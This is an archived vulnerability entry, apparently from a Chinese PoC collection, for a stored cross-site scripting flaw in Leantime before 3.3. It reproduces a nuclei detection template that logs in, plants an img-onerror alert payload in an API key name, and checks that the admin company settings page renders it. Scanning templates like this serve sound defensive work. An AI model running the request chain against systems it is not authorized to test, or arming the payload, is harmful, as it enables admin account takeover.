---
title: 'leantime-stored-xss: Leantime < 3.3 = Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: leantime
product: Leantime
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/leantime/leantime-stored-xss.yaml
biupoc_url: https://poc.biu.life/ti/6RnxuII95mSV2CNi-NQcCHfd8Oxs2c_zEoiV8xxOe6luljHNhrZ_RTCyBUq-Vpcjf_deWcP3CkXBaaVMGvSQAsCl78wwdxFJBuxrLGI
references:
- https://github.com/Leantime/leantime/security/advisories/GHSA-v4q9-437p-mhpg
- https://pentest-tools.com/vulnerabilities-exploits/leantime-33-cross-site-scripting_26578
- https://github.com/Leantime/leantime/security/advisories/GHSA-359m-fp6q-65r7
- https://github.com/advisories/GHSA-c39w-3pjx-qc7m
- https://nvd.nist.gov/vuln/detail/CVE-2024-27477
- https://www.vicarius.io/vsociety/posts/analyzing-leantime-xss-for-the-fun-time-diving-into-cve-2024-27477-for-a-beginner
- https://www.cvedetails.com/cve/CVE-2024-27477/
---

# leantime-stored-xss: Leantime < 3.3 = Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6RnxuII95mSV2CNi-NQcCHfd8Oxs2c_zEoiV8xxOe6luljHNhrZ_RTCyBUq-Vpcjf_deWcP3CkXBaaVMGvSQAsCl78wwdxFJBuxrLGI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Leantime
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Any low privileged user like manager, or editor, can create an API key with XSS payload. When admin will visit the Company page, the XSS will automatically get triggerred leading to the unauthorized action performed from the ADMIN account. Like, removing any user, or adding someone else as high privilege, and many more.

## PoC

```yaml
id: leantime-stored-xss

info:
  name: Leantime < 3.3 = Cross-Site Scripting
  author: iamnoooob,rootxharsh,pdresearch
  severity: high
  description: |
    Any low privileged user like manager, or editor, can create an API key with XSS payload. When admin will visit the Company page, the XSS will automatically get triggerred leading to the unauthorized action performed from the ADMIN account. Like, removing any user, or adding someone else as high privilege, and many more.
  reference:
    - https://github.com/advisories/GHSA-c39w-3pjx-qc7m
  classification:
    cwe-id: CWE-79,CWE-83
  tags: leantime,xss,stored,authenticated,vuln

flow: http(1) && http(2) && http(3)

variables:
  username: "{{username}}"
  password: "{{password}}"

http:
  - raw:
      - |
        POST /auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        redirectUrl=http%253A%252F%252F{{Hostname}}%252Fdashboard%252Fhome&username={{username}}&password={{password}}&login=Login

    matchers:
      - type: word
        part: body
        words:
          - /dashboard/home
        internal: true

  - raw:
      - |
        POST /api/newApiKey HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        save=1&firstname=%3Cimg+src%3Dx+onerror%3Dalert(document.domain)%3E&role=5&status=a&submitAction=Save

    matchers:
      - type: word
        part: body
        words:
          - 'message: "notification.api_key_created", style: "success"'
        internal: true

  - raw:
      - |
        GET /setting/editCompanySettings/ HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src=x onerror=alert(document.domain)>'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022005513f61fa706ac779598510e9460bc8a615dec37ff089edde989a315e3d9545022100ab3adfee16d4bc3f0491d77dd0f9f08ae8d5a729615db3e8001473dd19ec3129:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_leantime-stored-xss-leantime-3-3-cross-site-scripting.yaml`](../../pocs/2025/2025_leantime-stored-xss-leantime-3-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/leantime/leantime-stored-xss.yaml
- https://github.com/Leantime/leantime/security/advisories/GHSA-v4q9-437p-mhpg
- https://pentest-tools.com/vulnerabilities-exploits/leantime-33-cross-site-scripting_26578
- https://github.com/Leantime/leantime/security/advisories/GHSA-359m-fp6q-65r7
- https://github.com/advisories/GHSA-c39w-3pjx-qc7m
- https://nvd.nist.gov/vuln/detail/CVE-2024-27477
- https://www.vicarius.io/vsociety/posts/analyzing-leantime-xss-for-the-fun-time-diving-into-cve-2024-27477-for-a-beginner
- https://www.cvedetails.com/cve/CVE-2024-27477/
